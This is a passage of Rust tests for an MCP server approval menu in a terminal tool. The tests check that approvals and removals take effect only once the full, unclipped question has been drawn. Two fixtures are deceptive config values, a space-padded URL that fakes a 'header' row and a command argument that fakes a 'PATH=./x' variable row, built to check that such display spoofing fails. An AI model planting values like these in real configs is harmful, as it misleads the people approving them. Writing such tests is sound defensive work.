fn the_kept_list_filter_is_never_cut_inside_a_character() {
    let mut menu = three();
    let long = format!("{}\u{e9}", "a".repeat(NAME_CAPACITY - 1));
    menu.keep_list_filter(&long);
    assert_eq!(menu.list_filter().len(), NAME_CAPACITY - 1);
    menu.keep_list_filter("dat");
    assert_eq!(menu.list_filter(), "dat");
}

// --- MCP-Mc ------------------------------------------------------------------

/// `config`'s rows as the runtime shows them for approval, with digest `d`.
fn shown(config: &crate::mcp::config::ServerConfig) -> Option<Arc<ShownEntry>> {
    Some(Arc::new(ShownEntry {
        rows: crate::mcp::runtime::entry_rows(config),
        digest: "d".into(),
    }))
}

/// The approval's rows below its question, at `cols`.
fn approval_body(row: Row, cols: u16) -> Vec<String> {
    let mut menu = McpMenu::open(vec![row], 0, Instant::now());
    menu.press(Key::Enter);
    menu.press(Key::Enter);
    let rows = drawn(&menu, cols);
    assert!(rows[2].starts_with("  Approve "), "{rows:?}");
    rows[3..].to_vec()
}

#[test]
fn a_one_row_address_never_draws_a_wrapped_piece_as_a_header_row() {
    // opus-B MUST: a command line or an address the width wraps went on four
    // columns in, as a row of the entry's own does, so `.mcp.json` could
    // draw a variable or a header the child is never given. Every piece a
    // row wraps onto is led by `↳ `, whatever the entry holds. An address
    // `validate_endpoint` takes, at any width:
    use crate::mcp::config::ServerConfig;
    let url = format!(
        "https://a.example/mcp?q={}header: X-Team: blue",
        " ".repeat(300)
    );
    let mut http = pending("web");
    http.transport = Transport::Http;
    http.entry = shown(&ServerConfig::http("web", &url));
    for cols in [40u16, 60, 120] {
        let body = approval_body(http.clone(), cols);
        assert!(body[0].starts_with("    https://"), "{cols}: {body:?}");
        for row in &body[1..] {
            assert!(
                row.starts_with("  \u{21b3} "),
                "{cols}: {row:?} in {body:?}"
            );
        }
    }
}

#[test]
fn a_one_row_command_line_never_draws_a_wrapped_piece_as_a_variable_row() {
    // The same for a command line, whose bare words line up with the width:
    // `/bin/sh server.sh env: PATH=./x` at 22-26 columns is the entry
    // "`/bin/sh server.sh` with `PATH=./x`" unless its second piece is led.
    use crate::mcp::config::ServerConfig;
    let mut stdio = pending("proj");
    stdio.entry = shown(&ServerConfig::local(
        "proj",
        "/bin/sh",
        &["server.sh".into(), "env:".into(), "PATH=./x".into()],
    ));
    for cols in 22u16..=26 {
        let body = approval_body(stdio.clone(), cols);
        assert_eq!(body[0], "    /bin/sh server.sh", "{cols}: {body:?}");
        assert_eq!(body[1], "  \u{21b3} env: PATH=./x", "{cols}: {body:?}");
    }
}

#[test]
fn remove_and_reject_take_no_answer_before_a_frame_painted_the_question() {
    // opus-C, gpt6-C: as Approve takes no Enter before a frame drew it,
    // Remove and Reject take no answer before a frame drew their question --
    // a burst of Enters in one read never answers one nobody saw.
    let mut menu = three();
    menu.press(Key::Down);
    menu.press(Key::Down);
    menu.press(Key::Enter);
    menu.press(Key::Enter);
    assert_eq!(menu.screen(), Screen::Confirm(Choice::Remove));
    assert_eq!(menu.press(Key::Enter), Effect::None);
    assert_eq!(menu.screen(), Screen::Confirm(Choice::Remove));
    drawn(&menu, 120);
    // Written over since: no frame known to show it.
    menu.forget_drawn();
    assert_eq!(menu.press(Key::Enter), Effect::None);
    drawn(&menu, 120);
    assert!(matches!(
        menu.press(Key::Enter),
        Effect::Run(Run::Remove { .. })
    ));
    let mut menu = three();
    menu.press(Key::Enter);
    menu.press(Key::Down);
    menu.press(Key::Enter);
    assert_eq!(menu.screen(), Screen::Confirm(Choice::Reject));
    assert_eq!(menu.press(Key::Enter), Effect::None);
    drawn(&menu, 120);
    assert!(matches!(
        menu.press(Key::Enter),
        Effect::Run(Run::Reject { .. })
    ));
}

#[test]
fn a_question_whose_server_moved_to_the_other_file_is_cancelled() {
    // gpt6-C: the removal is of the name and the file the question named;
    // a read that finds the name in the other file now cancels it.
    let mut menu = three();
    menu.press(Key::Enter);
    menu.press(Key::Down);
    menu.press(Key::Down);
    menu.press(Key::Enter);
    assert_eq!(menu.screen(), Screen::Confirm(Choice::Remove));
    assert!(drawn(&menu, 120)[7].contains("Remove proj from .mcp.json?"));
    let mut moved = ready("proj");
    moved.source = Source::Profile;
    menu.take(vec![ready("fixture"), connecting("remote"), moved], 0);
    drawn(&menu, 120);
    assert_eq!(menu.press(Key::Enter), Effect::None);
    assert_eq!(menu.screen(), Screen::Server);
}

#[test]
fn up_and_down_on_a_question_leave_its_answer() {
    let mut menu = three();
    menu.press(Key::Down);
    menu.press(Key::Enter);
    menu.press(Key::Enter);
    let answer = |menu: &McpMenu| {
        let row = &menu.rows(120, 11, PALETTE).drawn()[7];
        row.contains("\u{1b}[1;38;5;255mno")
    };
    // Read after every key: a pair that each flipped it would cancel out.
    assert!(!answer(&menu));
    for key in [Key::Up, Key::Down] {
        menu.press(key);
        assert!(!answer(&menu), "{key:?} chose no");
    }
    menu.press(Key::Right);
    assert!(answer(&menu));
    for key in [Key::Down, Key::Up] {
        menu.press(key);
        assert!(answer(&menu), "{key:?} chose yes");
    }
    assert_eq!(menu.press(Key::Enter), Effect::None);
    assert_eq!(menu.screen(), Screen::Server);
}

#[test]
fn an_approval_below_twenty_columns_approves_nothing() {
    // An entry short enough that every row of it fits nineteen columns: only
    // the width rule refuses it there (its question is cut), and at twenty
    // the same entry is approved.
    let short = || Row {
        target: "/bin/sh".into(),
        entry: entry(&["command: /bin/sh"], "digest-s"),
        ..pending("proj")
    };
    let approval = |cols: u16| {
        let mut menu = McpMenu::open(vec![short()], 0, Instant::now());
        menu.press(Key::Enter);
        menu.press(Key::Enter);
        assert_eq!(menu.screen(), Screen::Confirm(Choice::Approve));
        let count = menu.height(cols, MAX_ROWS, 30);
        let rows = menu.rows(cols, count, PALETTE);
        assert!(
            rows.iter()
                .any(|row| plain(row).trim_end() == "    /bin/sh"),
            "{rows:?}"
        );
        menu.press(Key::Enter)
    };
    assert!(matches!(
        approval(19),
        Effect::Refused(why) if why.contains("couldn't show all")
    ));
    assert!(matches!(approval(20), Effect::Run(Run::Approve { .. })));
}

#[test]
fn opening_an_approval_again_forgets_the_one_drawn_before() {
    // The approval drawn, Esc, opened again: its Enter waits for a frame of
    // the screen now up, not the one drawn before it.
    let mut menu = three();
    menu.press(Key::Enter);
    menu.press(Key::Enter);
    drawn(&menu, 120);
    menu.press(Key::Escape);
    menu.press(Key::Enter);
    assert_eq!(menu.press(Key::Enter), Effect::None);
    assert_eq!(menu.screen(), Screen::Confirm(Choice::Approve));
}

#[test]
fn an_approval_drawn_for_one_server_approves_no_other() {
    // Two waiting servers with the same digest: what was drawn for one is no
    // approval of the other, should the open server change under it.
    let mut menu = McpMenu::open(vec![pending("one"), pending("two")], 0, Instant::now());
    menu.press(Key::Enter);
    menu.press(Key::Enter);
    drawn(&menu, 120);
    menu.selected = "two".into();
    assert_eq!(menu.press(Key::Enter), Effect::None);
}

#[test]
fn a_line_wider_on_the_screen_than_it_was_measured_is_not_drawn_whole() {
    // opus-B SHOULD 3: the wrap measures a character at a time and the row a
    // cluster at a time; a line the row has to cut with `…` is not all on
    // the screen, so Enter approves nothing. (No spelled row is known to
    // hold such a cluster; the rows here are put in as they are.)
    let mut wide = pending("wide");
    wide.entry = Some(Arc::new(ShownEntry {
        rows: vec![format!("command: {}", "\u{2764}\u{fe0f}".repeat(40))],
        digest: "d".into(),
    }));
    let mut menu = McpMenu::open(vec![wide], 0, Instant::now());
    menu.press(Key::Enter);
    menu.press(Key::Enter);
    let rows = drawn(&menu, 60);
    assert!(rows.iter().any(|row| row.ends_with('\u{2026}')), "{rows:?}");
    assert!(matches!(
        menu.press(Key::Enter),
        Effect::Refused(why) if why.contains("couldn't show all")
    ));
}

#[test]
fn a_panel_of_the_title_alone_draws_no_question_and_takes_no_answer() {
    // opus-X: at one row the screen's window was `count - 1` = 0, `lines -=
    // 1` underflowed (a wrap in a release build), every line was composed,
    // the question marked drawn, and `rows` cut it all away but the title.
    let mut menu = three();
    menu.press(Key::Down);
    menu.press(Key::Down);
    menu.press(Key::Enter);
    menu.press(Key::Enter);
    assert_eq!(menu.screen(), Screen::Confirm(Choice::Remove));
    assert_eq!(menu.rows(120, 1, PALETTE).len(), 1);
    assert_eq!(menu.press(Key::Enter), Effect::None, "answered unseen");
    assert_eq!(menu.screen(), Screen::Confirm(Choice::Remove));
    drawn(&menu, 120);
    assert!(matches!(
        menu.press(Key::Enter),
        Effect::Run(Run::Remove { .. })
    ));
}

#[test]
fn remove_keeps_the_file_it_acts_on_whole_and_shortens_a_long_name() {
    // opus-X: cut from its end, a long name pushed `from FILE?` off the row
    // while the question still counted as drawn.
    let long = "n".repeat(80);
    let ask = |cols: u16| {
        let mut menu = McpMenu::open(vec![ready(&long)], 0, Instant::now());
        menu.press(Key::Enter);
        menu.press(Key::Enter);
        assert_eq!(menu.screen(), Screen::Confirm(Choice::Remove));
        let rows = drawn(&menu, cols);
        let asked = rows
            .iter()
            .find(|row| row.contains("Remove "))
            .unwrap_or_else(|| panic!("{rows:?}"))
            .clone();
        (menu, asked)
    };
    let (mut menu, asked) = ask(80);
    assert!(
        asked.contains(" from ~/.xfx/mcp.json?   yes  no"),
        "{asked:?}"
    );
    assert!(asked.contains("n\u{2026} from"), "{asked:?}");
    assert!(matches!(
        menu.press(Key::Enter),
        Effect::Run(Run::Remove { .. })
    ));
    // Too narrow for the file and a cell of the name: said, and asked again
    // once a frame draws it whole.
    let (mut menu, asked) = ask(40);
    assert!(!asked.contains("mcp.json?"), "{asked:?}");
    assert!(matches!(
        menu.press(Key::Enter),
        Effect::Refused(why) if why.contains("couldn't show which file")
    ));
    assert_eq!(menu.screen(), Screen::Confirm(Choice::Remove));
    drawn(&menu, 120);
    assert!(matches!(
        menu.press(Key::Enter),
        Effect::Run(Run::Remove { .. })
    ));
}

#[test]
fn a_question_asked_again_waits_for_a_frame_of_its_own() {
    // opus-X pin: asking resets what the last question drew -- Esc does not,
    // so an answer to the second ask would ride on the first one's frame.
    let mut menu = three();
    menu.press(Key::Down);
    menu.press(Key::Down);
    menu.press(Key::Enter);
    menu.press(Key::Enter);
    drawn(&menu, 120);
    menu.press(Key::Escape);
    assert_eq!(menu.screen(), Screen::Server);
    menu.press(Key::Enter);
    assert_eq!(menu.screen(), Screen::Confirm(Choice::Remove));
    assert_eq!(menu.press(Key::Enter), Effect::None);
}

#[test]
fn a_wrapped_piece_wider_on_the_screen_than_it_was_measured_is_not_drawn_whole() {
    // opus-X pin, the `Continued` arm of `fits`: the first piece fits, and
    // the rest of the row -- `❤️` one cell a character, two a cluster --
    // would be cut on the screen.
    let wide = format!("{} {}", "x".repeat(30), "\u{2764}\u{fe0f}".repeat(30));
    let row = Row {
        entry: entry(&[&format!("command: {wide}")], "digest-w"),
        ..pending("proj")
    };
    let mut menu = McpMenu::open(vec![row], 0, Instant::now());
    menu.press(Key::Enter);
    menu.press(Key::Enter);
    let rows = drawn(&menu, 40);
    assert_eq!(
        rows[3].trim_end(),
        format!("    {}", "x".repeat(30)),
        "{rows:?}"
    );
    assert!(rows[4].starts_with("  \u{21b3} \u{2764}"), "{rows:?}");
    assert!(matches!(
        menu.press(Key::Enter),
        Effect::Refused(why) if why.contains("couldn't show all")
    ));
}

#[test]
fn a_name_cut_to_its_ellipsis_alone_is_not_a_question_drawn_whole() {
    // opus-Md: with one cell left beside ` from FILE?` a long name is a bare
    // `…`, which names no server. A name of one character fits that cell.
    let ask = |name: &str, cols: u16| {
        let mut menu = McpMenu::open(vec![ready(name)], 0, Instant::now());
        menu.press(Key::Enter);
        menu.press(Key::Enter);
        assert_eq!(menu.screen(), Screen::Confirm(Choice::Remove));
        let rows = drawn(&menu, cols);
        let asked = rows
            .iter()
            .find(|row| row.contains("Remove "))
            .unwrap_or_else(|| panic!("{rows:?}"))
            .clone();
        (menu.press(Key::Enter), asked)
    };
    // 42 columns: 30 for the question, 29 of them `Remove ` and the file.
    let long = "n".repeat(80);
    let (answer, asked) = ask(&long, 42);
    assert!(!asked.contains("Remove \u{2026} from"), "{asked:?}");
    assert!(
        matches!(answer, Effect::Refused(ref why) if why.contains("couldn't show which file")),
        "{answer:?}"
    );
    let (answer, asked) = ask(&long, 43);
    assert!(
        asked.contains("Remove n\u{2026} from ~/.xfx/mcp.json?"),
        "{asked:?}"
    );
    assert!(
        matches!(answer, Effect::Run(Run::Remove { .. })),
        "{answer:?}"
    );
    let (answer, asked) = ask("q", 42);
    assert!(
        asked.contains("Remove q from ~/.xfx/mcp.json?"),
        "{asked:?}"
    );
    assert!(
        matches!(answer, Effect::Run(Run::Remove { .. })),
        "{answer:?}"
    );
    // MCP-Mf: a first cluster two cells wide does not fit the one cell
    // beside the `…` -- at 43 columns the name was a bare `…` again. A
    // profile name written by hand can be one; a project name cannot.
    let wide = "\u{540d}\u{524d}\u{30b5}\u{30fc}\u{30d0}\u{30fc}";
    let (answer, asked) = ask(wide, 43);
    assert!(!asked.contains("Remove \u{2026} from"), "{asked:?}");
    assert!(
        matches!(answer, Effect::Refused(ref why) if why.contains("couldn't show which file")),
        "{answer:?}"
    );
    let (answer, asked) = ask(wide, 44);
    assert!(
        asked.contains("Remove \u{540d}\u{2026} from ~/.xfx/mcp.json?"),
        "{asked:?}"
    );
    assert!(
        matches!(answer, Effect::Run(Run::Remove { .. })),
        "{answer:?}"
    );
    // An empty name fits whole only where the question does: at 40 columns
    // `Remove  from ~/.xfx/mcp.json?` is a cell past the 28 there.
    let (answer, asked) = ask("", 40);
    assert!(
        matches!(answer, Effect::Refused(ref why) if why.contains("couldn't show which file")),
        "{answer:?} {asked:?}"
    );
    let (answer, asked) = ask("", 41);
    assert!(asked.contains("Remove  from ~/.xfx/mcp.json?"), "{asked:?}");
    assert!(
        matches!(answer, Effect::Run(Run::Remove { .. })),
        "{answer:?}"
    );
}

#[test]
fn p6_a_literal_server_beats_an_ordered_name_even_across_groups() {
    let mut menu = McpMenu::open(
        vec![ready("alpha"), pending("alpine"), ready("alp")],
        0,
        Instant::now(),
    );
    menu.set_filter("aln");
    assert!(drawn(&menu, 120).iter().any(|r| r.contains("alpine")));
    menu.set_filter("alpi");
    assert_eq!(menu.listed().0.len(), 1);
    menu.set_filter("aph");
    assert_eq!(menu.listed().0[0].name, "alpha");
    let rows = vec![ready("alpha"), pending("alphabet"), ready("aph")];
    menu.take_filtered(rows, 0, "aph");
    assert_eq!(
        menu.listed()
            .0
            .iter()
            .map(|r| r.name.as_str())
            .collect::<Vec<_>>(),
        ["aph"]
    );
}

#[test]
fn p6_delayed_tool_lists_obey_the_current_filter() {
    let mut menu = McpMenu::open(vec![connecting("remote")], 0, Instant::now());
    menu.press(Key::Enter);
    menu.set_filter("nothing-matches");
    menu.take_filtered(vec![ready("remote")], 0, "nothing-matches");
    assert_eq!(menu.tool_count(), 0);
    assert!(drawn(&menu, 120)
        .iter()
        .any(|r| r.contains("no matching tools.")));
    menu.set_filter("");
    assert_eq!(menu.tool_count(), 1);
}
